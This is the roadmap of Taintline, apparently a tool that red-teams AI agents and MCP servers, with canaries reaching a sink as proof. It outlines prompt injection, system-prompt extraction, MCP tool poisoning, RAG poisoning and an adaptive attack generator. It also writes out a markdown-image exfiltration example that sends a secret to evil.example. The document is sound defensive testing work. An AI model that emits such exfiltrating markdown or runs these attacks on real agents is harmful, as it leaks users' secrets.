# Roadmap

Written 2026-12-12, at v0.3.1. This file is the plan from here. The milestones that built the
first release (M0 to M7) are in [docs/ROADMAP.md](docs/ROADMAP.md); the order of work toward a
product enterprises buy is in [docs/ENTERPRISE_PLAN.md](docs/ENTERPRISE_PLAN.md).

## What Taintline is for

Taintline tests whether an AI agent can be made to do what it must not: leak a secret, call a tool it
wasn't allowed to, act for the wrong user. It counts a failure only when it can **prove** it happened.
The usual proof is a planted secret (a canary) arriving at the attacker's sink. It never relies on
another model's opinion. Every result carries a confidence interval and a trust verdict, and can be
packed into a signed evidence bundle that anyone can check.

Other tools (promptfoo, garak, PyRIT) already scan broadly for jailbreaks and harmful text. Taintline
doesn't try to catch up with them there. It aims to be the tool whose agent and MCP findings hold up
when someone checks them.

## The rule for new work

> **A test belongs in Taintline only if its result can be proven by an observable fact:** a canary
> reached the sink, a forbidden tool ran, another user's data appeared, a limit was blown.
> If deciding the result needs a model's judgement, it doesn't belong here.

The [rules from the first build](docs/ROADMAP.md#rules-while-building) still apply: every network path
goes through the scope gate, every new attack family comes with a baseline and a positive control,
errors are never counted as "secure", and nothing is claimed until a real run backs it.

## Where it stands (2026-12-12)

- 8 labs, 24 tasks, 106 attacks (plus translations); MCP attacks (tool errors, poisoned parameter descriptions,
  rug pulls, shadowed tools); attacks in 5 languages; all ten OWASP LLM Top 10 (2025) tags.
- Targets: your own agent (`--agent command`, with LangGraph and OpenAI Agents SDK examples), agents
  you can't script (`session`: Claude Code, Claude Desktop, Cursor), your own MCP server (`--target`),
  and chat endpoints (`blackbox`).
- Proof and reporting: sink-proven leaks, a trust verdict, `compare`, `findings.md`, signed evidence
  bundles, SARIF and OCSF, run history (`runs`, `serve`) and a web console.
- Guarding: `audit` (MCP client configs, cross-server lethal trifecta, typosquats), `monitor`
  (rug pulls), a GitHub Action.

## Coverage map

How each kind of risk is, or will be, proven. OWASP ids are from the LLM Top 10 (2025).

| Risk | OWASP | Status | How it's proven |
|---|---|---|---|
| Prompt injection (direct and indirect) | LLM01 | ✅ built | canary at the sink |
| Sensitive data and secret exposure | LLM02 | ✅ built | canary at the sink |
| Tool call security, tool authorization | LLM06 | ✅ built | tool log + sink |
| MCP security (poisoning, rug pull, shadowing, trifecta) | LLM03, LLM01 | ✅ built | sink; `audit` and `monitor` for static checks |
| System prompt leakage | LLM07 | ✅ built (unreleased); no real-model run yet | a canary in the system prompt arrives at the sink (indirect) or shows in the answer (direct) |
| Improper output handling (markdown-image exfiltration) | LLM05 | ⏳ Now | rendering the agent's answer fetches a URL that carries the canary |
| RAG and vector store poisoning | LLM08, LLM04 | ⏳ Next | a poisoned document in the retrieval store leads to a sink hit |
| Cross-user isolation | LLM02 | ⏳ Next | user A's canary shows up in user B's session or at the sink |
| Excessive agency, permission boundaries | LLM06 | ⏳ Next | a forbidden action is recorded in the lab's action log |
| Resource exhaustion (runaway loops, token blow-up) | LLM10 | ⏳ Next | tool calls or tokens exceed a set multiple of the baseline |
| Package hallucination (installing a package that doesn't exist) | LLM09, LLM03 | ⏳ Next | an install request for an unregistered name reaches the lab's package index |
| Identity and authorization (OAuth on MCP) | LLM06 | ⏳ Then | token passthrough or scope misuse observed at the lab's auth server |
| Multi-agent chains | LLM01, LLM06 | 🔜 Later | agent A reads the poison, agent B leaks it; sink hit |
| Jailbreak that leads to an action | LLM01 | 🔜 Later | only when the jailbreak causes a sink hit or a forbidden tool call |
| Jailbreak to harmful text, toxicity, bias | LLM01, LLM09 | ❌ not planned | needs a judge; other tools cover it |
| Hallucination in general | LLM09 | ❌ not planned | not a security fact Taintline can prove |
| Model extraction or theft | — | ❌ not planned | a different product |

## Now: v0.4

**1. System prompt leakage.** Plant a canary in the agent's system prompt, then run attacks that try to
get it out: asking for it directly, through the agent's answer, or by sending it somewhere. It counts as
a leak when the canary shows up in the final answer or arrives at the sink (decoded forms included, as
for every canary). The answer and the sink are reported separately.
*Exit:* a run on every lab with a clean baseline, a positive control, and one real model.
*Status (2026-12-12):* built and in `selftest` (canary, three attacks, a direct `user_prompt` surface,
report section, evidence checks); see [docs/ATTACKS.md](docs/ATTACKS.md#system-prompt-leakage). Exit not
met: no real-model run yet.

**2. Markdown-image exfiltration (improper output handling).** Chat clients render an agent's markdown,
and rendering `![](https://evil.example/?d=SECRET)` sends the secret to that URL without anyone
clicking anything. Add a *renderer* step that does what a client does: after the trial, it renders the
final answer and fetches its image URLs, through the scope gate and only to the sink. Report "would
leak if rendered" separately from leaks through tool calls.
*Exit:* sink-proven leaks through rendering on at least one lab, with the renderer off in the baseline.

**Alongside:** publish one finding from real runs (for example the Claude Code sessions) and get the
first outside users. Ten users will set the order of what follows better than this file can.

## Next: v0.5, new labs for agent boundaries

**3. RAG lab.** A retrieval server (search plus fetch over a small local document store) where one
document carries the injection. Same canary-and-sink proof. Covers the case where the attacker only
controls one document in a knowledge base.

**4. Cross-user isolation lab.** A two-tenant service: the agent acts for user B, and user A's data
holds a canary. It counts as a leak when A's canary shows up in B's session or at the sink. Few tools
test this, and it is what multi-tenant copilots get wrong.

**5. Excessive agency oracle.** Each lab gets a list of forbidden actions (delete, write outside a
folder, pay, change settings), recorded by the lab server itself. An attack succeeds when a forbidden
action runs, even if no data leaves. This covers permission boundaries and tool authorization.

**6. Resource exhaustion.** Attacks that push the agent into loops or huge outputs. The result is
measured against the clean baseline (tool calls, tokens, wall time) and counted when it goes over a
set multiple. Lab-only: never against a live service.

**7. Package hallucination.** A lab package index that knows which names exist. An agent that tries to
install a name that doesn't exist (one an attacker could register) is recorded there.

*Exit for v0.5:* each new lab or oracle has a baseline, a positive control, a selftest entry and one
real-model run, and the trust block knows about it.

## Then: v0.6, attacks that adapt, and more ways in

**8. Adaptive attacker.** A model rewrites a failed attack and tries again, rewarded only by the sink or
the forbidden-action log. The model writes attacks; it never decides whether one worked. Every
generated attack is saved, so the run can be replayed and the attack added to the library.

**9. OpenAPI import.** Turn an OpenAPI spec into lab tools, so a team can test how an agent behaves
with their own API without writing an MCP server.

**10. More agent frameworks and model hosts.** Examples or adapters for the Claude Agent SDK and
CrewAI next to LangGraph and the OpenAI Agents SDK; Amazon Bedrock and Google Vertex AI as model
endpoints.

**11. Identity and authorization on MCP.** A lab with an OAuth server, to test token passthrough,
confused-deputy calls and over-broad scopes on remote MCP servers.

## Later

- Multi-agent lab (one agent reads, another acts).
- A real browser: the browser attacks against a Playwright MCP server instead of the simulated lab.
- Jailbreak attacks, counted only when they cause an action.
- Platform pieces (scheduler, SSO, roles, a Helm chart), built when design partners ask for them,
  self-hosted first. See [docs/ENTERPRISE_PLAN.md](docs/ENTERPRISE_PLAN.md#phase-3-enterprise-platform-months-3-to-6-only-after-phase-2).

## Technology choices

| Technology | Decision | Why |
|---|---|---|
| Docker | ✅ keep | demo image, isolated labs |
| OpenAPI | ✅ v0.6 | a way to test real APIs (item 9) |
| JWT and OAuth | ✅ v0.6 | as something to *test* on MCP servers (item 11) |
| AWS Bedrock, Google Vertex AI | ✅ v0.6 | as model endpoints (item 10), not for hosting |
| Kubernetes | 🔜 later | a Helm chart when a customer self-hosts |
| Kafka | ❌ not planned | infrastructure for a large hosted platform; a CLI and a local server don't need it |
| eBPF | ❌ not planned | kernel runtime monitoring is a different product; the sink already proves data left |
| Hosted SaaS | ❌ not now | enterprises won't send agent transcripts to a new vendor; self-hosted first |

## Not doing

- An LLM judge for any verdict.
- Generic jailbreak or harmful-content scanning.
- Real denial-of-service against anything outside the labs.
- More attacks or labs for their own sake: each new one must cover a risk the coverage map lacks.

## Suggest a change

Open an issue that names the risk, a real agent or system where it matters, and **the observable fact
that would prove it**. Without that last part, it doesn't fit the rule above.
